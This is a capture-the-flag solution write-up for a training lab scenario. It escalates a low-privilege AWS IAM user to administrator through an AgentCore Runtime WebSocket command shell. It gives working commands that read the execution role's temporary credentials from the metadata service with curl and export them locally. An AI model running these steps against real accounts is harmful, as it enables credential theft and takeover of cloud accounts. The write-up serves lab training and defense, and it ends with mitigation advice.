# Solution: AgentCore Runtime Command Shell to Admin

The bedrock-008 path is the WebSocket shell variant of the AgentCore privilege escalation family. Where bedrock-004 collapses the attack to a single synchronous POST via `InvokeAgentRuntimeCommand`, bedrock-008 uses `InvokeAgentRuntimeCommandShell` to open a persistent interactive shell session over WebSocket. The result is the same -- full admin credentials extracted from the MicroVM Metadata Service -- but the transport mechanism is fundamentally different, and the capabilities are broader.

`InvokeAgentRuntimeCommandShell` establishes a WebSocket connection to the runtime's microVM, giving the attacker a full PTY shell session as root. The protocol uses binary frames with a one-byte channel prefix: `0x00` for stdin (sending commands), `0x01` for PTY output (stdout and stderr combined), `0x02` for service diagnostics, `0x03` for status JSON (shell ID, exit codes), `0x04` for terminal resize, `0x05` for heartbeats, and `0xFF` for close. The shell persists for up to one hour and can be reconnected using a `?shellId=` query parameter -- meaning an attacker who gets interrupted can pick up exactly where they left off.

This is more dangerous than the single-command variant in several respects. First, the attacker gets an interactive environment -- they can enumerate the microVM filesystem, inspect running processes, probe network connectivity, and pivot laterally within the VM before even touching the metadata service. Second, the persistent session makes it trivial to run multi-step exploitation chains that would be awkward to express as a single shell one-liner. Third, the WebSocket transport is harder to inspect with traditional HTTP-layer monitoring tools because the actual commands travel as binary frames inside an upgraded connection, not as plaintext request bodies.

The same preconditions apply as bedrock-004: the target runtime must exist with a privileged execution role, must use IAM Inbound Auth (not JWT), and must be in READY state. The additional requirement for bedrock-008 is that the runtime must have been created or redeployed after June 5, 2026 -- the command shell endpoint was not available on runtimes provisioned before that date.

## The Challenge

You start as `pl-prod-bedrock-008-to-admin-starting-user`, a low-privilege IAM user with one meaningful permission: `bedrock-agentcore:InvokeAgentRuntimeCommandShell` scoped to `*`. There is no `iam:PassRole`, no `bedrock-agentcore:CreateAgentRuntime`, no Lambda, nothing else interesting. The attack does not require creating any AWS resources.

Your target is `pl-prod-bedrock-008-to-admin-target-role`, an IAM role with `AdministratorAccess` that is already attached as the execution role for the `pl-prod-bedrock-008-to-admin-target-runtime` AgentCore Runtime. That runtime was deployed by Terraform and is sitting in READY state with IAM Inbound Auth, waiting.

Start by loading your credentials from the Terraform outputs:

```bash
cd /path/to/pathfinding-labs
MODULE_OUTPUT=$(terraform output -json | jq -r '.single_account_privesc_one_hop_to_admin_bedrock_008_bedrockagentcore_invokeagentcommandshell.value')
export AWS_ACCESS_KEY_ID=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_access_key_id')
export AWS_SECRET_ACCESS_KEY=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_secret_access_key')
unset AWS_SESSION_TOKEN
RUNTIME_ARN=$(echo "$MODULE_OUTPUT" | jq -r '.target_runtime_arn')
```

Verify your identity:

```bash
aws sts get-caller-identity
# Returns: pl-prod-bedrock-008-to-admin-starting-user
```

## Reconnaissance

Before touching the runtime, confirm you're starting from nothing:

```bash
aws ssm get-parameter --name /pathfinding-labs/flags/bedrock-008-to-admin --query 'Parameter.Value' --output text
# AccessDenied — no admin access yet
```

If you have the helpful `bedrock-agentcore:ListAgentRuntimes` permission, enumerate what's deployed:

```bash
aws bedrock-agentcore list-agent-runtimes
```

You'll see `pl-prod-bedrock-008-to-admin-target-runtime` in the output. Now confirm the two things that make it exploitable -- its execution role and its Inbound Auth type:

```bash
aws bedrock-agentcore get-agent-runtime \
  --agent-runtime-id "$RUNTIME_ARN"
```

The response will show the execution role ARN (`pl-prod-bedrock-008-to-admin-target-role`) and that `inboundAuthType` is set to `IAM`. That's your confirmation: the role is privileged, the auth type is vulnerable, the runtime is in READY state. You have everything you need.

In a real engagement you'd cross-reference the execution role ARN against IAM to understand what it can do -- a quick `iam:GetRole` or `iam:ListAttachedRolePolicies` call reveals the AdministratorAccess attachment.

## Exploitation

This is where bedrock-008 diverges from bedrock-004. Instead of a single synchronous POST that runs a command and returns, you are opening a persistent interactive shell session over WebSocket. The difference is like the difference between running a single `ssh user@host 'command'` and opening a full `ssh user@host` interactive terminal.

The WebSocket endpoint lives at:

```
wss://bedrock-agentcore.<region>.amazonaws.com/runtimes/<url-encoded-runtime-arn>/ws/shells
```

The connection requires a SigV4-signed WebSocket upgrade request and an `X-Bedrock-AgentCore-Session-Id` header with a value of at least 33 characters. Once the upgrade completes, you have a bidirectional binary channel.

The binary framing protocol uses a one-byte channel prefix on every frame:

| Byte | Channel | Direction |
|------|---------|-----------|
| `0x00` | stdin | Client to server |
| `0x01` | PTY output | Server to client |
| `0x02` | Service diagnostics | Server to client |
| `0x03` | Status JSON | Server to client |
| `0x04` | Resize | Client to server |
| `0x05` | Heartbeat | Bidirectional |
| `0xFF` | Close | Bidirectional |

To run a command, you send a binary frame consisting of `0x00` followed by the command bytes (terminated with a newline). The output comes back in `0x01` frames. You are running as root inside the Firecracker microVM.

Use the shell to query the MicroVM Metadata Service via IMDSv2 -- the same metadata endpoint that EC2 uses, exposed to anything running inside the VM:

```bash
# Inside the WebSocket shell (sent as 0x00 stdin frames):
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600") \
  && ROLE=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/) \
  && curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE
```

The `0x01` PTY output frames will contain the credential JSON:

```json
{
  "AccessKeyId": "ASIA...",
  "SecretAccessKey": "...",
  "Token": "...",
  "Expiration": "2026-..."
}
```

Extract those three values and export them locally:

```bash
export AWS_ACCESS_KEY_ID="ASIA..."
export AWS_SECRET_ACCESS_KEY="..."
export AWS_SESSION_TOKEN="..."
```

You are now operating as `pl-prod-bedrock-008-to-admin-target-role`. Note that the WebSocket shell session remains open -- you could continue to interact with the microVM, enumerate its filesystem, or use it as a persistent foothold. The shell persists for up to one hour, and you can reconnect to the same session by appending `?shellId=<your-shell-id>` to the endpoint URL.

## Verification

Confirm the new identity:

```bash
aws sts get-caller-identity
# Returns: pl-prod-bedrock-008-to-admin-target-role
```

Prove admin access with something the starting user could never do:

```bash
aws iam list-users --max-items 1
```

If you see IAM users in the output, the escalation worked. You went from one low-privilege API permission to full account administrator through a WebSocket shell session.

## Capture the Flag

With administrative credentials in your environment, read the CTF flag from SSM Parameter Store. The `AdministratorAccess` managed policy attached to `pl-prod-bedrock-008-to-admin-target-role` includes `ssm:GetParameter` on all resources, so this is a straight read:

```bash
aws ssm get-parameter \
  --name /pathfinding-labs/flags/bedrock-008-to-admin \
  --query 'Parameter.Value' \
  --output text
```

The parameter path follows the standard Pathfinding Labs convention: `/pathfinding-labs/flags/<scenario-id>`. Because you are currently operating as the admin role (your environment variables hold its temporary credentials from MMDS), the call succeeds and returns the flag value. That value is the proof of end-to-end exploitation.

## What Happened

You started with a single permission -- `bedrock-agentcore:InvokeAgentRuntimeCommandShell` -- and ended with full account administrator access. No resources created, no IAM modifications, no PassRole dance. The attack used a WebSocket shell session to gain persistent interactive root access inside the target runtime's microVM, then extracted the execution role credentials from the metadata service.

The underlying pattern is the same as bedrock-004 and the broader MMDS exfiltration family (SSM StartSession, CodeBuild StartBuild, etc.): **access an existing compute resource that already carries elevated permissions, reach the metadata service from inside it, and extract those credentials.** What makes bedrock-008 distinct is the persistent interactive shell. Where bedrock-004 gives you a single synchronous command, the WebSocket shell gives you a full PTY with binary stdin/stdout framing, session persistence for up to an hour, and the ability to reconnect. This makes it not just a credential exfiltration vector but a persistent foothold inside the microVM -- an attacker could use the shell for lateral enumeration, file inspection, and process analysis in addition to the MMDS extraction.

The critical defensive insight remains: restricting `iam:PassRole` is not sufficient. The targeted runtime was already configured with a privileged role by someone else. Organizations must treat `InvokeAgentRuntimeCommandShell` with the same gravity as `ssm:StartSession` on privileged instances: scope it to specific non-privileged resources, deny it at the SCP level for everything else, and alert immediately on any unexpected caller. The WebSocket shell variant is arguably more dangerous than the single-command API because the persistent session gives attackers time to explore and pivot, and the binary WebSocket framing makes network-level inspection more difficult than monitoring HTTP request bodies.
